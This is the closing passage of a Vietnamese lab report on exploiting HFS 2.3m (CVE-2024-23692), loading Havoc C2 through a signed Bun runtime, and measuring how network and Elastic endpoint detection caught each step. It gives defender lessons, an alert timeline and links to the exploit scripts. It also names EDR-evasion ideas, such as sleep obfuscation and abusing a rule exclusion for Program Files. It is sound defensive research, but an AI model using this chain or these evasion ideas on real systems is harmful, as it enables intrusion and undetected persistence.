Kết luận của tôi sau khi đối chiếu: lớp mạng đã bắt **ngay từ request khai thác đầu tiên** (22 alert CVE) và **ngay lúc C2 bắt tay** (3 alert Havoc TLS), không cần agent trên nạn nhân. Lớp host cho biết **ai chạy, lệnh gì, tiến trình cha là gì, và có shellcode trong RAM**. Ví dụ điển hình: alert PowerShell 12:33:58 và memory signature — chỉ có host mới thấy. Nhưng alert endpoint **không nằm trong SO Alerts page** (base filter `tags:alert`); muốn thấy phải Hunt `event.module: endpoint and event.kind: alert`. Nếu tôi là defender, tôi sẽ không để khoảng trống này.

## 8. Việc tôi chưa làm, nếu làm thật thì sao, và bài học cho defender

### 8.1. Tôi dừng ở đâu

Tôi dừng ở **session C2**. Chưa làm: discovery (`T1087`), credential access, persistence, lateral movement, exfil (`T1041`). Vòng msf có `getsystem` và named pipe, nhưng đó là v0 tôi đã bỏ; chuỗi cuối (PoC → Bun → Havoc) dừng ở session. Vì vậy báo cáo không tính T1087/T1041, và mọi kết luận về "BYOSI" chỉ trong phạm vi này.

### 8.2. Nếu làm thật, tôi sẽ đi tiếp thế nào — và chỗ dễ bị bắt

Tôi không viết hướng dẫn tấn công chi tiết ở đây; chỉ nêu hướng và rủi ro:

- **Discovery trên host** sẽ thêm nhiều `cmd.exe`/process dưới cùng parent `hfs.exe`. Với tôi, host telemetry đã ghi command line đầy đủ; càng nhiều lệnh, càng dễ tạo cụm hành vi bị rule command-line bắt. Lợi thế duy nhất của tôi là foothold chạy dưới user thường (ít quyền), không phải "ẩn".
- **Persistence** (Run key, scheduled task, service) đẩy tôi sang vùng rule hành vi host — những thứ tôi đã thấy bắn (callback, stack, signed-module). Lại còn cần admin cho service; token hiện tại không có.
- **Privilege escalation/credential access** là chỗ tôi chắc chắn bị bắt nhiều hơn: `getsystem` qua named pipe đã bị ghi; các kiểu đọc credential/LSASS thường là vùng EDR canh gắt. Tôi chưa thử.
- **Exfil** có thể dùng lại kênh TLS tới `192.168.100.1:443` hoặc HTTP 8080, nhưng khối lượng và thời điểm bất thường là điểm dễ lộ; tôi chưa có thử nghiệm.
- **Về bộ nhớ:** hướng tôi sẽ thử là build Demon có sleep obfuscation (Ekko/Foliage/Zilean) hoặc đổi cơ chế gọi shellcode khỏi callback `EnumUILanguagesW`. Tôi **chưa làm** và không có bằng chứng nó tránh được memory signature.

Càng đi sâu, tôi càng phải đánh đổi: lợi thế "runtime ký số + shellcode trong RAM" đã bị memory signature bắt; mọi bước sau chỉ thêm artifact.

### 8.3. Bài học cho defender (từ phía tôi)

1. **Signed ≠ benign.** `hfs.exe → cmd.exe → curl.exe / bun.exe` với Bun ký số vẫn là chuỗi đáng ngờ. Tôi giữ được verdict "đáng ngờ" chính nhờ parent-child + module provenance.
2. **Memory signature bắt được shellcode, nhưng detect không chặn.** Nếu SOC không đưa alert endpoint vào tầm nhìn, C2 vẫn sống. Tôi đã sống được vì policy detect; đừng đọc kết quả này như "EDR thất bại".
3. **Hai lớp không thay thế nhau.** Mạng bắt exploit (22 alert) và C2 TLS (3 alert) mà không cần agent; host nói ai/lệnh gì/tiến trình cha. Ngược lại, 265 alert endpoint cả ngày không nằm trong SO Alerts page. Cần cả hai, và cần biết chỗ nào alert host không tới được SOC.
4. **Rule exclusion là blind spot có chủ đích.** Rule signed-module tha `c:\program files\*`; tôi tận dụng được chỉ vì lab đã cho admin để đặt Bun vào đó. Defender nên hỏi: ai được ghi vào `C:\Program Files`? Những binary ký số nằm đó có được theo dõi tiếp không?
5. **Root cause vẫn là HFS 2.3m.** Một tham số `search` đủ để chạy lệnh. Vá/bỏ HFS cũ, không đặt web server chạy bằng user thường, và giám sát tiến trình con của web server là những việc rẻ hơn nhiều so với đuổi theo từng runtime.
6. **Thời gian và phạm vi.** 193 alert, 265 alert endpoint, 36 alert PowerShell — nhưng 22 CVE + 3 Havoc TLS là tín hiệu chính. Đừng để con số lớn làm mờ hai rule cốt lõi. (Và nhớ: 147 Critical lúc 13:57 +07 chỉ là một thời điểm; 265 là cả ngày.)

## 9. Bảng timeline

| Giờ (UTC) | Giờ (+07) | Việc / điều tôi thấy |
|---|---|---|
| 03:35–03:48 | 10:35–10:48 | v0 msf: `QPjCeaSE.exe` trong Temp; `getsystem` → named pipe `xnfpta` (10:48) |
| 06:40–07:01 | 13:40–14:01 | v0: `HwlrPHpjVfLW.exe` qua `certutil`; UI hiển thị **147 Critical lúc 13:57** |
| 10:30–11:00 | 17:30–18:00 | thử `--ps`; **35 alert** `Suspicious PowerShell Execution` trước 12:00Z |
| 11:16–11:31 | 18:16–18:31 | cửa sổ 15 phút: **14 `cmd.exe` + 7 `deno.exe`** (stage cũ chạy lặp) |
| 11:28:44–11:28:56 | 18:28:44–18:28:56 | Deno chạy 7 lần; **7 alert** `Suspicious JavaScript Execution via Deno` (11:28:50–11:28:57) |
| 12:20 | 19:20 | mở cửa sổ đo chính |
| 12:26:53 | 19:26:53 | request exploit đầu tiên chạy được (tải `stage.bat`) |
| 12:29:20–12:30:08 | 19:29–19:30 | loạt request thử: `echo`, `type`, `dir`, `curl` |
| 12:29:57 | 19:29:57 | **7 lần** tải `stage.bat` do thiếu `{.break.}` |
| 12:33:58 | 19:33:58 | `--ps` lần cuối → **1 alert** PowerShell; chuyển mặc định `cmd /c` |
| 12:34:34 | 19:34:34 | **7 lần** tải `stage.bat` (vẫn chưa `{.break.}`) |
| 12:34:44–12:34:53 | 19:34:44–19:34:53 | tải `bun.exe`; tải `bun_loader.js`, `run_bun.bat`; **Bun lần 1** từ `C:\Users\windows` |
| 12:34:58–12:35:01 | 19:34:58–19:35:01 | `Shellcode API behavior from a signed module`; `Windows.Trojan.Generic` |
| 12:34:59 | 19:34:59 | alert Havoc TLS đầu tiên; kết nối 443 đóng (RSTO) |
| 12:39:32–12:39:45 | 19:39:32–19:39:45 | **Bun lần 2** từ `C:\Program Files\Bun` (12:39:39); TLS 12:39:43; 12:39:45 chỉ còn `Windows.Trojan.Generic` |
| 12:51:46–12:51:49 | 19:51:46–19:51:49 | **Bun lần 3**; 12:51:47 callback + stack trailing bytes; 12:51:48 TLS; 12:51:49 Generic |
| sau 12:51 | — | host `192.168.100.130:53370 → 192.168.100.1:443` **ESTABLISHED**; Havoc **3 session** `bun.exe` |
| — | — | tổng cửa sổ: **193** Suricata, 74 `http`, 74 `file`, 54 conn, 3 ssl, 138 Sysmon, **7 alert / 5 rule** |

Mốc 12:34:59 / 12:39:43 / 12:51:48 là giờ của 3 alert Havoc TLS (lần lượt `.792`, `.784`, `.795Z`). Các mốc v0 (03–07Z), `--ps` (10:30–11:00Z) và Deno (11:28Z) nằm ngoài cửa sổ 12:20–12:55Z, chỉ đưa vào để thấy bức tranh cả ngày.

## 10. Nguồn và liên kết

- Báo cáo: [doc-4.7.md](doc-4.7.md) — mục 4.7.1–4.7.4.
- Quá trình nâng cấp v0 → v3: [evolution-msf-to-byosi.md](evolution-msf-to-byosi.md).
- Số liệu/truy vấn: [evidence/s7-findings.md](evidence/s7-findings.md) (§1–§8).
- Bảng đối chiếu rule Elastic: [evidence/s7-elastic-evasion.md](evidence/s7-elastic-evasion.md).
- Ảnh: [evidence/s7-01-havoc-listener.png](evidence/s7-01-havoc-listener.png), [evidence/s7-02-havoc-sessions.png](evidence/s7-02-havoc-sessions.png).
- Script: [scripts/hfs_cve2024_23692.py](scripts/hfs_cve2024_23692.py), [scripts/bun_loader.js](scripts/bun_loader.js), [scripts/deno_loader.js](scripts/deno_loader.js), [scripts/stage.bat](scripts/stage.bat), [scripts/run_bun.bat](scripts/run_bun.bat).
- Lịch sử tài liệu S7: commit `7e477c4`, `40d1b8a`, `4ba60ef`, `216b1c9`, `6646542`.
- Tổng quan kịch bản: [readme.md](readme.md).
